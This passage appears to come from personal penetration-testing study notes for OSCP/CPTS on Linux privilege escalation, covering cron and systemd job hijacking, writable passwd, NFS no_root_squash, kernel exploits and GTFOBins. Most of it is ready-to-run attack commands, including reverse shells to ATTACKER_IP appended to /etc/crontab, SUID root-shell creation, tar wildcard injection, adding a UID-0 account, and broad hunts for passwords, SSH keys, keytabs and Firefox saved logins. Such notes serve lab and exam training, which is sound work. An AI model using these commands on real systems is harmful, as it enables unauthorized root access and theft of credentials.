Snapshot tools miss short-lived jobs that start and exit between polls. pspy watches `/proc` and filesystem events, so it catches millisecond-long root processes and shows the **exact path** root runs.

**Run it when:** crontab is empty but something is clearly scheduled, the scheduler is a systemd timer, or linpeas hints at cron without naming the job.

```
# ── TARGET MACHINE ────────────────────────────────────────────
chmod +x /tmp/pspy64 && /tmp/pspy64     # watch 2–5 min; UID=0 = root
# CMD: UID=0 PID=1937 | /bin/bash /opt/monitoring/health_report.sh   ← real path + interval
```

Spotted a `UID=0` script? `ls -la` it. Writable (incl. group-writable) → append payload → wait → use the canary trick to confirm.

#### Exploit

There are two ways to abuse scheduled jobs: **add your own job**, or **trick an existing one into running your code**.

##### A — Add a new job (write access to cron's own files)

If you can write to any of these, you can tell cron to run anything as root:

|Location|Line format|
|---|---|
|`/etc/crontab`|`* * * * * root <command>` (has a USER field)|
|`/etc/cron.d/<file>`|same format as `/etc/crontab`|
|`/var/spool/cron/crontabs/root`|`* * * * * <command>` (no USER field — runs as root)|

```
# ── TARGET MACHINE ────────────────────────────────────────────
ls -la /etc/crontab /etc/cron.d /var/spool/cron/crontabs/ 2>/dev/null   # anything writable?
echo '* * * * * root bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"' >> /etc/crontab
# start `nc -lvnp 4444` on the attacker first, then wait up to a minute
```

> **If your job never fires:** some cron builds (e.g. Debian's) **refuse files** that aren't root-owned or that are group/world-writable — a file _you_ create in `/etc/cron.d/` will be owned by you and silently ignored. Appending to an existing root-owned file works better; failing that, use B.

##### B — Hijack an existing job — writable script

```
# ── TARGET MACHINE ────────────────────────────────────────────
ls -la /path/script.sh                           # writable? (incl. GROUP write)
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> /path/script.sh
# wait one interval, then:
/tmp/rootbash -p                                 # -p is CRITICAL
```

##### C — Hijack an existing job — missing script / no full path

```
# ── TARGET MACHINE ────────────────────────────────────────────
grep "^PATH" /etc/crontab                        # cron's own PATH — any dir you can write?
cat > /home/user/antivirus.sh << 'EOF'
#!/bin/bash
bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"
EOF
chmod +x /home/user/antivirus.sh                 # start `nc -lvnp 4444` first
```

##### D — Wildcard injection (`tar *`)

A root job running `tar czf backup.tgz *` in a dir you can write: filenames starting with `--` become tar **options**.

```
# ── TARGET MACHINE — inside the directory tar runs in ─────────
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
# wait for the job → /tmp/rootbash -p
```

> **[FIELD NOTE] Canary first — confirm you're editing the file root RUNS:**
> 
> ```
> echo 'touch /tmp/canary_$(date +%s)' >> /path/script.sh
> # no /tmp/canary_* after one interval? → wrong copy → use pspy to find the real path
> ```

#### systemd timers vs long-running services

The modern replacement for cron — and a vector old checklists miss. Two cases that behave **very differently**:

- **Timer that RE-EXECUTES a script each run** → edit the script; it fires on the next tick. **Easy — prefer this.**
- **Long-running `Type=simple` daemon (`while true`)** → the process holds the OLD code in memory and won't re-read your edit. Restarting it as non-root hits a polkit password prompt, and you can't `kill` a root PID. Usually **not** exploitable unless `Restart=always` and you can make it exit.

```
# ── TARGET MACHINE ────────────────────────────────────────────
systemctl list-timers --all
systemctl cat <unit>.service      # ExecStart= is the exact path root runs
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> script.sh   # → /tmp/rootbash -p
```

> **`/tmp` mounted `noexec`?** (`mount | grep /tmp`) The SUID-bash-in-`/tmp` trick won't run. Use a reverse-shell payload, or write `rootbash` to `/dev/shm` or a home dir.

#### Gotchas

> **[FIELD NOTE] Group-writable counts.** `-rwxrwxr-- root:devops` is writable by anyone in `devops` — check `id`. A group-writable root script is the actual vector on many boxes and is easy to miss if you only look for `rwxrwxrwx`.

> **[FIELD NOTE] Stock `sessionclean` is NOT a vector.** The Debian/Ubuntu PHP session-cleanup cron is safe as shipped. Only a _modified_ copy is exploitable.

---

### 3.6 Writable passwd or readable shadow

**Check:** `ls -la /etc/passwd /etc/shadow` · **Vulnerable if:** `/etc/passwd` is writable by you, `/etc/shadow` is readable, or a sudo/SUID file tool (§3.2 / §3.3) can write or read them.

> **How these files work:** `/etc/passwd` lists every account, one per line: `name:x:UID:GID:comment:home:shell`. The `x` means "the password hash is in `/etc/shadow`" (root-only). **UID 0 = root**, whatever the name. If a hash is written in place of the `x`, Linux uses it — that's why a writable `/etc/passwd` gives root.

The exploit: add a second account with **UID 0** and a password you choose.

```
# ── ATTACKER or TARGET ────────────────────────────────────────
openssl passwd -1 -salt X pass123        # → $1$X$...

# ── TARGET MACHINE ────────────────────────────────────────────
echo 'hacker:$1$X$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd   # UID 0 = root
su hacker                                 # password: pass123 → id → uid=0
```

**Quicker variant:** delete root's `x` so root has **no password** (`root::0:0:…`). Back the file up first; it changes the real root account (note it for cleanup):

```
# ── TARGET MACHINE ────────────────────────────────────────────
cp /etc/passwd /tmp/passwd.bak
# remove the x in root's line → empty password field
sed -i 's/^root:x:/root::/' /etc/passwd
# no password prompt
su
# afterwards: restore the original
cp /tmp/passwd.bak /etc/passwd
```

> Adding your own UID-0 user (above) is cleaner: it doesn't touch the real root account.

**Readable `/etc/shadow`?** Copy it out and crack it → [[john]] (Linux /etc/shadow). Reading a shadow line:

```
htb-student:$y$j9T$3QSBB6…f8Ms:18955:0:99999:7:::
user        hash ($id$salt$hash)  last change · min · max · warn · inactive · expire
```

|Password field|Meaning|
|---|---|
|`$y$…` / `$6$…` / `$1$…`|A real hash → crack it (the `$id$` says which algorithm → [[credentials]] §3)|
|`!` or `*` (or `!` in front of a hash)|**Locked**: no password login (SSH keys / Kerberos may still work)|
|empty (`user::…`)|**No password** at all → `su user`|

**Old passwords: `/etc/security/opasswd`.** PAM keeps users' previous passwords here to stop reuse. Root-only by default, but check: a readable copy gives old hashes (often weak **MD5 `$1$`**), and old passwords show the user's **pattern** (`Summer2023!` → try `Winter2026!`).

```
# ── TARGET MACHINE ────────────────────────────────────────────
ls -la /etc/security/opasswd
# user:UID:count:hash1,hash2,…
cat /etc/security/opasswd
```

---

### 3.7 Credentials & SSH Keys

**Check:** history files, configs, linpeas' password sections, `~/.ssh/` · **Vulnerable if:** you find a password or a readable private key. Domain-joined? → [[#Kerberos credentials on Linux|Kerberos credentials on Linux]].

Not an exploit — just reading what's lying around. Config files (`config.php`, `.env`, `wp-config.php`), logs and history files are the usual places; linpeas has dedicated sections that search them for you.

```
# ── TARGET MACHINE ────────────────────────────────────────────
grep -a -iA3 "password" /tmp/lp.txt          # linpeas already searched configs/logs for you
# e.g. /var/www/html/config.php: $conn = new mysqli(localhost, 'db_user', 'password123');

su -                                         # try every found password against root…
su <user>                                    # …and every real user (needs a TTY)
sudo -l                                      # …and as a sudo password
```

- **Password reuse is the norm** — a DB password is frequently also a system user's (or root's) password. Try it everywhere, including SSH from your box.
- **Readable private key** (`/home/*/.ssh/id_rsa`, `/root/.ssh/id_rsa`) → copy it to your box, `chmod 600`, `ssh -i`. Full workflow → [[ssh]]. **Hunt keys and protected files** (keys have no fixed name, so search the content):

```
# ── TARGET MACHINE ────────────────────────────────────────────
# private keys under ANY name (id_ed25519, backup.key, SSH.private…)
grep -rlE '^-{5}BEGIN [A-Z0-9 ]*PRIVATE KEY-{5}$' /home /root /opt /var /etc /tmp 2>/dev/null
# documents / archives / password databases worth cracking
# (Word, Excel, PowerPoint incl. templates, OpenDocument, PDF, KeePass, archives)
find / \( -name '*.kdbx' -o -name '*.zip' -o -name '*.7z' -o -name '*.rar' -o -name '*.doc*' -o -name '*.xls*' -o -name '*.xlt*' -o -name '*.ppt*' -o -name '*.pot*' -o -name '*.od?' -o -name '*.pdf' \) 2>/dev/null | grep -vE '^/(proc|sys|usr|snap)|/lib/|fonts|/share/'
```

Copy hits to your box. Encrypted key or protected file → [[john]] (`ssh2john` / `office2john` / `keepass2john`).

- Where to hunt and how to crack what you find → [[credentials]].

#### Credential hunting checklist (files · history · logs · browsers)

**Think about the box's role first:** a web server → app configs and DB creds; a DB server → `my.cnf`, dumps; a desktop → browser, keyring, notes; a backup host → scripts with service passwords. Search there first.

**1. Config files** (`.conf` · `.config` · `.cnf`) — list them, then only show the ones that mention a password:

```
# ── TARGET MACHINE ────────────────────────────────────────────
# config files outside the noisy system folders
find / \( -name "*.conf" -o -name "*.config" -o -name "*.cnf" \) 2>/dev/null | grep -vE '^/(proc|sys|usr/share|usr/lib|snap)|/lib/|fonts|doc' > /tmp/confs.txt
wc -l /tmp/confs.txt
# lines with user/pass in them (comments skipped), file name in front
xargs -a /tmp/confs.txt grep -HiE '^[^#;]*(user|pass|pwd)' 2>/dev/null
```

**2. Databases** (SQLite files, SQL dumps):

```
# ── TARGET MACHINE ────────────────────────────────────────────
find / \( -name "*.db" -o -name "*.sqlite*" -o -name "*.sql" \) 2>/dev/null | grep -vE '^/(proc|sys|usr|snap)|/lib/|cache/dictionaries'
# open one: tables, then dump the users table
sqlite3 <file.db> ".tables"
sqlite3 <file.db> "select * from users;"
```

**3. Notes** (`.txt` or **no extension at all**):

```
# ── TARGET MACHINE ────────────────────────────────────────────
find /home /root /opt /var/www -type f \( -name "*.txt" -o ! -name "*.*" \) 2>/dev/null | grep -v '/\.'
```

**4. Scripts** (passwords hard-coded so they run unattended):

```
# ── TARGET MACHINE ────────────────────────────────────────────
find /home /opt /var /srv /usr/local /etc/cron* \( -name "*.sh" -o -name "*.py" -o -name "*.pl" -o -name "*.go" -o -name "*.jar" -o -name "*.c" \) 2>/dev/null | grep -vE '/lib/|site-packages|dist-packages'
# then grep them
grep -rliE 'pass|pwd|secret|token' /opt /home /usr/local/bin /etc/cron* 2>/dev/null
```

**5. Cron jobs** — the command line itself sometimes carries a password: `cat /etc/crontab; ls -la /etc/cron.*/` → §3.5.

**6. History and shell startup files** (all users, if readable):

```
# ── TARGET MACHINE ────────────────────────────────────────────
# last lines of every user's bash files (history, .bashrc, .bash_profile)
tail -n 20 /home/*/.bash* /root/.bash* 2>/dev/null
cat /home/*/.zsh_history /home/*/.mysql_history /home/*/.python_history 2>/dev/null
```

> Look for passwords **typed as arguments**: `mysql -u root -pS3cret`, `/tmp/api.py cry0l1t3 6mX4UP1eWH3HXK`, `sshpass -p …`, `curl -u user:pass`.

**7. Logs** — readable as root or in the **`adm`** group (§3.1):

|Log|Holds|
|---|---|
|`/var/log/auth.log` (Debian) · `/var/log/secure` (RHEL)|Logins, `sudo` commands, failed logins (sometimes a password typed into the username field)|
|`/var/log/syslog` · `/var/log/messages`|General system / service activity|
|`/var/log/apache2/` · `/var/log/httpd/` · `/var/log/nginx/`|Web requests (credentials in GET parameters)|
|`/var/log/mysql*` · `/var/log/mail.log`|Service logs (DB / mail auth)|
|`/var/log/cron`|Cron runs (script paths)|

```
# ── TARGET MACHINE ────────────────────────────────────────────
# sudo commands, logins, user/password changes across all logs (gz included)
zgrep -iE 'COMMAND=|session opened|accepted|password changed|new user|failed password' /var/log/* 2>/dev/null | tail -50
# password strings anywhere in the logs
grep -riE 'pass(word)?=|pwd=' /var/log 2>/dev/null | head -50
```

**8. Browser saved passwords (Firefox)** — encrypted per user, but decryptable offline:

```
# ── TARGET MACHINE ────────────────────────────────────────────
# a profile with logins.json = saved logins
ls -la /home/*/.mozilla/firefox/*/logins.json 2>/dev/null
# copy the whole profile folder to your box (needs logins.json + key4.db) → [[file_transfers]]
tar czf /tmp/ffprofile.tgz -C /home/<user>/.mozilla/firefox <profile>.default-release
```

```
# ── ATTACKER MACHINE ──────────────────────────────────────────
# firefox_decrypt (github.com/unode/firefox_decrypt) reads logins.json + key4.db
tar xzf ffprofile.tgz
python3 firefox_decrypt.py ./<profile>.default-release
#   Website:  https://www.inlanefreight.com
#   Username: 'cry0l1t3'
#   Password: 'FzXUxJemKm6g2lGh'
```

> No master password set (the usual case) = decrypts straight away. If it asks for one, try passwords you've already found.

**8b. Packet captures** — plaintext logins (FTP, HTTP, SNMP…) inside `.pcap` files:

```
# ── TARGET MACHINE ────────────────────────────────────────────
find / \( -name "*.pcap" -o -name "*.pcapng" -o -name "*.cap" \) 2>/dev/null
```

→ copy to Kali, run Pcredz / Wireshark → [[credentials]] §1 _Network traffic_. Root on the box? You can also sniff live with `tcpdump` (same section).

**9. Memory / keyrings** — root-only tools read passwords of logged-in desktop users and keyrings (GNOME Keyring, KWallet). Same category as the Windows tools in [[0.7 cred_harvesting]] §4.

> **LaZagne (Linux)** — transfer the whole `Linux/` folder, run `python3 laZagne.py all` as user then root → [[lazagne]]
> 
> 📝 **mimipenguin — my lab steps** _(to fill in)_
> 
> - Get it onto the box:
> - Run it:
> - Reading the output:

Every hit → creds table. For recovered passwords, try `su`, SSH, `sudo -l` and other hosts (§3.7 above). Don't treat a Kerberos ticket or keytab as a plaintext password.

#### Kerberos credentials on Linux

> **When:** you find a domain identity in your user/group output, a Kerberos cache in the environment, or a service script referencing a keytab. A Linux machine does not need to be domain-joined to use Kerberos.

**Check for AD integration**

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
# Check whether the machine is joined to a Kerberos realm
realm list
# Check whether SSSD or winbind is running
ps -eo comm | grep -E '^(sssd|winbindd)$'
```

- `configured: kerberos-member` → check the realm and allowed logins in the output.
- SSSD or winbind running → possible AD integration.
- No output does not rule out Kerberos usage.

**Check for keytabs**

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
# Check whether the standard keytab exists and inspect its permissions
ls -l /etc/krb5.keytab
```

- Look for `.keytab` or `.kt` files, or `kinit -k -t` in service scripts.
- A keytab contains long-term keys for a user, service or machine identity.
- Try as your current user first → [[0.7 cred_harvesting#7. Linux Kerberos — Pass-the-Ticket from Linux|0.7 §7]].

**Check for a Kerberos credential cache**

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
# Check the cache location configured for your session
printenv KRB5CCNAME
```

- A configured cache location or a `krb5cc_…` file indicates possible Kerberos credentials with a limited lifetime.
- No output does not rule out a cache.
- Check the cache → [[0.7 cred_harvesting#7. Linux Kerberos — Pass-the-Ticket from Linux|0.7 §7]].

**Check local privileges**

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
# Check your current identity and group memberships
id
```

- A domain user or group with local sudo rights → possible local escalation path if you can authenticate as that identity. Re-run §3.2 Sudo under that identity.
- Already root? Protected credential files may now be accessible. Revisit them → [[0.7 cred_harvesting#7. Linux Kerberos — Pass-the-Ticket from Linux|0.7 §7]]. This is credential harvesting, not local privesc.
- **Try as the current user first:** check readable credential files before escalating. A service identity may have a different set of local permissions.
- **Local escalation:** a usable keytab or cache is not root by itself. Check whether the identity can log in locally and whether its actual sudo rules grant higher privileges. AD group membership alone does not guarantee Linux sudo rights.

> **Report it:** if a readable credential file or service identity leads to local escalation, record the file permissions, the identity's actual local sudo rights and the resulting privilege level. Redact the credential material.

---

### 3.8 NFS no_root_squash

**Check:** `cat /etc/exports` (on the target) or `showmount -e <target>` (from your box) · **Vulnerable if:** an export has `no_root_squash` and you can mount it from your machine as root. More NFS enumeration → [[enumeration]] (NFS section).

An NFS export with `no_root_squash` treats root on **your** machine as root on the share. Create a SUID-root binary in the share from your box, then run it on the target.

```
# ── TARGET MACHINE — check the exports ────────────────────────
cat /etc/exports                  # e.g. /tmp *(rw,no_root_squash)

# ── ATTACKER MACHINE (as root) ────────────────────────────────
showmount -e <target_ip>
mkdir /tmp/nfs && mount -o rw <target_ip>:/tmp /tmp/nfs   # use the exported path you found
cat > /tmp/nfs/x.c << 'EOF'
#include <unistd.h>
#include <stdlib.h>
int main(){ setgid(0); setuid(0); system("/bin/bash -p"); return 0; }
EOF
gcc /tmp/nfs/x.c -o /tmp/nfs/x -static && chmod +s /tmp/nfs/x

# ── TARGET MACHINE ────────────────────────────────────────────
/tmp/x                            # → id → uid=0(root)
```

> `-static` avoids "GLIBC version not found" errors when your Kali libc is newer than the target's.

---

### 3.9 Kernel / Public Exploits — LAST RESORT

**Check:** `uname -r`, `cat /etc/os-release`, LES / linpeas · **Vulnerable if:** a CVE matches the exact kernel/package version **and** its requirements — try only after §3.1–3.8.

Misconfiguration privesc abuses software set up poorly. Public exploits abuse a **bug in the software itself** (a CVE with published PoC).

```
# ── ATTACKER MACHINE ──────────────────────────────────────────
searchsploit linux kernel <ver>
searchsploit -m <path>            # copy it locally, then READ it

# Worth knowing:
#   PwnKit     CVE-2021-4034  polkit pkexec — extremely widespread
#   DirtyPipe  CVE-2022-0847  kernel 5.8 – 5.16.11
#   DirtyCOW   CVE-2016-5195  kernel < 4.8.3

# ── TARGET MACHINE ────────────────────────────────────────────
which gcc                         # compiler present? if not, compile on attacker (-static)
gcc /tmp/e.c -o /tmp/e -static && /tmp/e
```

> **READ before running — kernel exploits can crash the box.** A version match ≠ exploitable (back-ported patches, module disabled, wrong arch). Exhaust §3.1–3.8 first.

---

## 4. Situational Awareness — know the box

Not vectors themselves, but they tell you who's here, what runs, and where to look next.

### Users & groups

```
# ── TARGET MACHINE ────────────────────────────────────────────
id                              # ← MOST IMPORTANT — groups map straight to attack paths
id <otheruser>
sudo -l                         # what can I run as root?

env                             # creds / API keys / odd PATH entries
cat ~/.bash_history ~/.zsh_history 2>/dev/null
cat /home/*/.bash_history 2>/dev/null

cat /etc/passwd | grep -vE "nologin|false" | cut -d: -f1   # real (login) users only
cat /etc/shadow 2>/dev/null     # normally root-only — always try
ls -la /home/*/ /root 2>/dev/null
find / -name id_rsa -o -name authorized_keys 2>/dev/null
```

> **App-admin ≠ system-root.** A database row or web login with `role=admin` means nothing at the OS level. Keep the two buckets separate. **`sudo -l` asking for a password you don't have = that path is closed.** Don't guess.

Domain identities can appear in Linux user and group lookups even when they are not listed in `/etc/passwd`. If you find domain users or AD services, follow [[#Kerberos credentials on Linux]].

### Operating system & processes

```
# ── TARGET MACHINE ────────────────────────────────────────────
hostname                        # role hint (db01, web-prod…)
uname -a; cat /proc/version     # kernel → searchsploit (last resort)
cat /etc/os-release             # distro / version
dpkg -l | grep -iE "sudo|php|apache|nginx|mysql"    # vulnerable versions (rpm -qa on RHEL)
ps aux; ps axjf                 # root processes running scripts (axjf = tree view)
```

### Network

```
# ── TARGET MACHINE ────────────────────────────────────────────
ip a; ip route                  # extra interfaces = pivot; docker0 = containers present
ss -tulpn                       # listening ports (netstat -tulpn on older boxes)
cat /etc/hosts /etc/resolv.conf # internal hostnames / DNS (AD hint → [[0.0 index]])
ip neigh                        # recently contacted hosts = pivot candidates
```

> **Services bound to 127.0.0.1** (DB, redis, admin panel) aren't reachable from outside — but you're inside. Default creds and unauthenticated access are common. Port-forward to reach them from your box → [[pivoting]].

### Writable files & secrets

```
# ── TARGET MACHINE ────────────────────────────────────────────
# WRITABLE things root might run or read (skip pseudo-filesystems)
find / -writable -type f 2>/dev/null | grep -vE "^/(proc|sys|run|dev|tmp)"
find / -writable -type d 2>/dev/null | grep -vE "^/(proc|sys|run|dev|tmp)"

# SECRETS — non-standard scripts and configs live in /opt and /var/www
ls -la /opt/ /var/www/html/ /home/
find / \( -name "*.conf" -o -name ".env" -o -name "*.bak" \) 2>/dev/null
find / -name "config.php" 2>/dev/null | xargs grep -iE "pass|secret" 2>/dev/null

# recently modified / large files
find / -mmin -10 -type f 2>/dev/null | grep -vE "^/(proc|sys)"
```

> **Always:** `2>/dev/null` on `find` (permission errors bury the output) and `ls -la`, not `ls` (dotfiles like `.env` are hidden otherwise). Wrap `-o` conditions in `\( … \)` so they combine with other filters correctly.

---

## 5. Reference

### GTFOBins — which filter to use

[gtfobins.github.io](https://gtfobins.github.io/) — search the binary's name, then click the filter that matches **how you found it**:

|Filter|Use when the binary came from…|
|---|---|
|`sudo`|`sudo -l`|
|`suid`|`find … -perm -4000`|
|`capabilities`|`getcap -r /`|
|`file-read`|you can only read files (grab `/etc/shadow`)|
|`file-write`|you can only write files (add a root user to `/etc/passwd`)|
|`shell`|the binary can spawn a shell|

```
# ── TARGET MACHINE — common one-liners ────────────────────────
# sudo
sudo vim -c ':!/bin/bash'
sudo find . -exec /bin/bash \; -quit
sudo awk 'BEGIN {system("/bin/bash")}'
sudo less /etc/passwd            # then type: !bash
sudo env /bin/bash

# SUID (note the -p — preserves euid=root)
./find . -exec /bin/sh -p \; -quit
./env /bin/sh -p
python3 -c 'import os; os.execl("/bin/sh","sh","-p")'

# capabilities (cap_setuid)
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

---

## 6. Exam Tips (CPTS / OSCP)

- **No linpeas? Paste the §1 offline triage script** — it flags GTFOBins hits and, more importantly, **non-standard SUID binaries**.
- **`id` then `sudo -l` first.** A group (docker/lxd/disk) or a NOPASSWD entry ends many boxes in two minutes.
- **Read the run-as part of `sudo -l`** — `(user2 : user2)` is lateral movement (`sudo -u user2`), not a dead end. And check `sudo -V`: a vulnerable sudo needs no sudo rights at all.
- **Stabilise before `sudo`/`su`** — "Authentication failure" with the right password usually means no TTY.
- **On a custom SUID binary, `strings` before anything else** — how it calls its helper picks your exploit.
- **`-p`, always.** `uid=0(root)` is the win even if `gid=` and the prompt still show your user.
- **Empty crontab ≠ no job** — run `systemctl list-timers --all` **and** pspy.
- **Group-writable counts** — `root:<yourgroup>` on a root-run script is a full vector.
- **Canary before you wait** — confirm root runs the exact copy you edited.
- **Credential reuse** — test every found password against `su`, SSH and `sudo -l`.
- **Linux Kerberos:** check readable keytabs and caches before and after local escalation on a Kerberos-enabled host. A ticket is not a password; check whether the identity grants local privileges or only access to network services → [[#Kerberos credentials on Linux]].
- **OSCP: linpeas finds, you exploit.** Never rely on a tool's automatic exploitation; do each step by hand and screenshot it for the report.
- **OSCP: Metasploit is one machine only** — `local_exploit_suggester` counts. Use LES / manual review instead.
- **CPTS: explain, don't just exploit.** For each privesc, the report should say what was misconfigured, why it gave root, and how to fix it.
- **Report-ready:** for every step, keep the exact command, its output, and a screenshot showing `id` / `hostname` / the flag. Both exams grade on reproducibility.
- **Kernel exploits last** — and read the source first.